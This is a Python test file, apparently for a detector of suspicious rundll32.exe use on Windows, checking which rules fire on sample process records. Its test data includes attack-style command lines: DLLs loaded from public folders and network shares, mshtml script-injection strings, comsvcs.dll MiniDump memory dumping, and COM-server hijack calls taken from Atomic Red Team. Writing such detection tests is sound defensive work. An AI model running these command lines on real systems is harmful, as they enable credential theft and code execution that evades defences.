                (r"C:\PROGRA~2\V\x.dll,Update", temp, False), (r"C:\PROGRA~2\V\x.dll,Update", "a.exe", False),
                (r"C:\PROGRA~2\V\x.dll,Update", "", False), (r"C:\PROGRA~2\V\x.dll,Run", x64, False),
                (r"C:\PROGRA~1\V\x.dll,Run", x86, False), (r"C:\PROGRA~3\x.dll,Run", x86, False),
                (r"D:\PROGRA~2\V\x.dll,Run", x86, False), (r"C:\PROGRA~2\..\Users\Public\x.dll,Run", x86, False),
                (r"C:\PROGRA~2\V\a.txt:x.dll,Run", x86, False), (r'C:\PROGRA~2\V\mshtml.dll,RunHTMLApplication "x"', x86, False)):
            with self.subTest(call=call, parent=parent):
                self.assertEqual(findings({**lolbin("rundll32.exe", call), "ParentImage": parent}),
                                 ({}, {"R1"}) if low else ({"R1": "medium"}, set()))

    def test_r15_windows_tasks_started_by_the_service_manager_are_low(self):
        aepdu, srrstr = "aepdu.dll,AePduRunUpdate", "/d srrstr.dll,ExecuteScheduledSPPCreation"
        for call, parent, folder, low in (
                (aepdu, "services.exe", SYSTEM_DIR, True), (srrstr, "services.exe", SYSTEM_DIR, True),
                (srrstr.removeprefix("/d "), "services.exe", SYSTEM_DIR, True),
                (aepdu, "WmiPrvSE.exe", SYSTEM_DIR, False), (srrstr, "wsmprovhost.exe", SYSTEM_DIR, False),
                ("srrstr.dll,xyz", "services.exe", SYSTEM_DIR, False), ("other.dll,AePduRunUpdate", "services.exe", SYSTEM_DIR, False),
                (aepdu, "services.exe", "C:\\PerfLogs\\", False), (aepdu, "services.exe", "", False)):
            with self.subTest(call=call, parent=parent, folder=folder):
                record = {**lolbin("rundll32.exe", call), "ParentImage": SYSTEM_DIR + parent, "CurrentDirectory": folder}
                self.assertEqual(findings(record), ({}, {"R15"}) if low else ({"R15": "medium"}, set()))
        # A planted copy is still found through the current directory or its own path.
        planted = {**lolbin("rundll32.exe", srrstr), "ParentImage": SYSTEM_DIR + "services.exe", "CurrentDirectory": USER_DIR}
        self.assertEqual(findings(planted), ({"R1": "medium", "R15": "medium"}, set()))
        moved = {**planted, "CommandLine": rf"rundll32.exe {USER_DIR}aepdu.dll,AePduRunUpdate", "CurrentDirectory": SYSTEM_DIR}
        self.assertEqual(findings(moved), ({"R1": "medium", "R15": "medium"}, set()))
        # Event 7 still exposes a copy that Windows found somewhere else, for example through PATH.
        task = {**planted, "CurrentDirectory": SYSTEM_DIR}
        self.assertEqual(findings(task, image_load(USER_DIR + "srrstr.dll", signed=False)), ({"R12": "high"}, {"R15"}))



class LeadingSwitchTests(unittest.TestCase):
    """Windows also writes "rundll32.exe /d module,export": the switch must not hide a call or change its level."""

    def test_switch_never_changes_the_result(self):
        for call, expected in (
                (r"C:\Users\Public\a.dll,Start", {"R1"}), (r'"C:\Users\Public\a.dll",Start', {"R1"}), (r"C:\Users\Public\a.dll Start", {"R1"}),
                (r"C:\Users\Public\a.dll", {"R1"}), (r"\\host\share\a.dll,#1", {"R1"}), ('mshtml.dll,RunHTMLApplication "x"', {"R1"}),
                (r'javascript:"\..\mshtml,RunHTMLApplication ";x', {"R1"}), (r'about:"\..\mshtml,RunHTMLApplication "<script>x</script>', {"M3"}),
                ("zipfldr.dll,RouteTheCall calc.exe", {"R3"}), (r"advpack.dll,LaunchINFSectionW C:\Lab\x.inf,Install,1,", {"R4"}),
                (r"url.dll,FileProtocolHandler C:\Lab\x.hta", {"R5"}), (r"shell32.dll,Control_RunDLL C:\Users\Public\a.cpl", {"R6"}),
                (r"shell32.dll,#44 C:\Users\Public\a.cpl", {"R6"}), (r"desk.cpl,InstallScreenSaver C:\Lab\x.scr", {"R7"}),
                (r"comsvcs.dll,MiniDump 612 C:\Lab\l.dmp full", {"R8"}), ("dfshim.dll,ShOpenVerbApplication https://example.invalid/x.application", {"R9"}),
                ("a.dat,Start", {"R16"}), ("", {"R14"}),
                # Ordinary calls stay quiet.
                ("acproxy.dll,PerformAutochkOperations", set()), ("shell32.dll,Control_RunDLL timedate.cpl", set()), (r"C:\Program Files\V\x.dll,Run", set())):
            plain = findings(lolbin("rundll32.exe", call))
            self.assertEqual(set(plain[0]), expected)
            for switch in ("/d ", "/D  ", "/d\t", "/d /d "):
                with self.subTest(call=call, switch=switch):
                    self.assertEqual(findings(lolbin("rundll32.exe", switch + call)), plain)

    def test_module_is_read_after_the_switch(self):
        parsed = detect([lolbin("rundll32.exe", r'/d "C:\Users\lab\my dir\a.dll",Start one /d two')])[0]["features"]
        self.assertEqual([parsed[k] for k in ("target_path", "rundll_module_name", "rundll_export_name", "rundll_export_arguments")],
                         [r"C:\Users\lab\my dir\a.dll", "a.dll", "Start", "one /d two"])
        relative = {**lolbin("rundll32.exe", "/d a.dll,Start"), "CurrentDirectory": USER_DIR}
        self.assertEqual(findings(relative), ({"R1": "medium"}, set()))

    def test_known_windows_module_after_the_switch_is_low_from_a_remote_parent(self):
        for tail in ("acproxy.dll,PerformAutochkOperations", r"C:\Program Files\V\x.dll,Run"):
            record = {**lolbin("rundll32.exe", "/d " + tail), "ParentImage": SYSTEM_DIR + "services.exe"}
            self.assertEqual(findings(record), ({}, {"R15"}))

    def test_only_a_slash_and_one_letter_is_a_switch(self):
        for call, target in (("//host/share/a.dll,#1", "//host/share/a.dll"), ("/d/x.dll,Run", "/d/x.dll"),
                             ("-localserver 22d8c27b", None), ("-sta {22d8c27b-47a1-48d1-ad08-7da7abd79617}", None)):
            with self.subTest(call=call):
                parsed = detect([lolbin("rundll32.exe", call)])[0]["features"]
                self.assertEqual((parsed["target_path"], parsed["no_arguments"]), (target, False))



class ComServerTests(unittest.TestCase):
    """R17: rundll32 loads a registered COM server that is named by CLSID or ProgID."""

    def test_sta_switch_with_a_clsid_or_progid(self):
        clsid = "{B5F8350B-0548-48B1-A6EE-88BD00B4A5E7}"  # Atomic Red Team T1546.015, test 1
        for call, server in (
                (f"-sta {clsid}", clsid), (f'-sta "{clsid}"', clsid), (f"/sta {clsid}", clsid), (f"-STA  {clsid}", clsid),
                (f"-stagggg {clsid}", clsid), (f"/d -sta {clsid}", clsid),
                ('-sta "AtomicTest"', "AtomicTest"), ("-sta scripting.dictionary", "scripting.dictionary")):
            with self.subTest(call=call):
                record = lolbin("rundll32.exe", call)
                self.assertEqual(findings(record), ({"R17": "medium"}, set()))
                (alert,) = detect([record])[0]["alerts"]
                self.assertEqual(alert["evidence"]["com_server"], server)

    def test_localserver_switch_with_any_other_server(self):
        clsid = "{B5F8350B-0548-48B1-A6EE-88BD00B4A5E7}"  # Atomic Red Team T1546.015, test 3
        for call, server in (
                (f"-localserver {clsid}", clsid), (f'-localserver "{clsid}"', clsid), (f"/LocalServer  {clsid}", clsid),
                (f"/d -localserver {clsid}", clsid),
                # Without braces: the call in the Hexacorn post, then two that only resemble the CLSID of Windows.
                ("-localserver 01234567-0123-0123-0123-0123456789ab", "01234567-0123-0123-0123-0123456789ab"),
                ("-localserver 22d8c27b-47a1-48d1-ad08-7da7abd79618", "22d8c27b-47a1-48d1-ad08-7da7abd79618"),
                ("-localserver 22d8c27b", "22d8c27b"), ("-localserver AtomicTest", "AtomicTest")):
            with self.subTest(call=call):
                record = lolbin("rundll32.exe", call)
                self.assertEqual(findings(record), ({"R17": "medium"}, set()))
                (alert,) = detect([record])[0]["alerts"]
                self.assertEqual(alert["evidence"]["com_server"], server)

    def test_the_server_windows_starts_itself_is_recorded_without_an_alert(self):
        clsid = "22d8c27b-47a1-48d1-ad08-7da7abd79617"
        for call in (f"-localserver {clsid}", f'-localserver "{clsid}"', f"-localserver {{{clsid.upper()}}}", f"/d -LocalServer {clsid} 1 2"):
            with self.subTest(call=call):
                record = lolbin("rundll32.exe", call)
                self.assertEqual(findings(record), ({}, {"R17"}))
                self.assertEqual(findings(record, image_load(SYSTEM_DIR + "x.dll")), ({}, {"R17"}))
                # Someone can point this CLSID at their own DLL; R12 still sees that DLL load.
                self.assertEqual(findings(record, image_load(USER_DIR + "x.dll", signed=False)), ({"R12": "high"}, {"R17"}))
        self.assertEqual(findings(lolbin("rundll32.exe", f"-sta {clsid}")), ({"R17": "medium"}, set()))  # never seen from Windows

    def test_other_calls_are_not_read_as_com_loading(self):
        for call in ("-sta", "-localserver", "shell32.dll,Control_RunDLL timedate.cpl -sta x",
                     "shell32.dll,SHCreateLocalServerRunDll {9aa46009-3ce0-458a-a354-715610a075e6} -Embedding"):
            with self.subTest(call=call):
                self.assertEqual(findings(lolbin("rundll32.exe", call)), ({}, set()))
        self.assertNotIn("R17", findings(lolbin("mshta.exe", "-sta {B5F8350B-0548-48B1-A6EE-88BD00B4A5E7}"))[0])


if __name__ == "__main__":
    unittest.main()
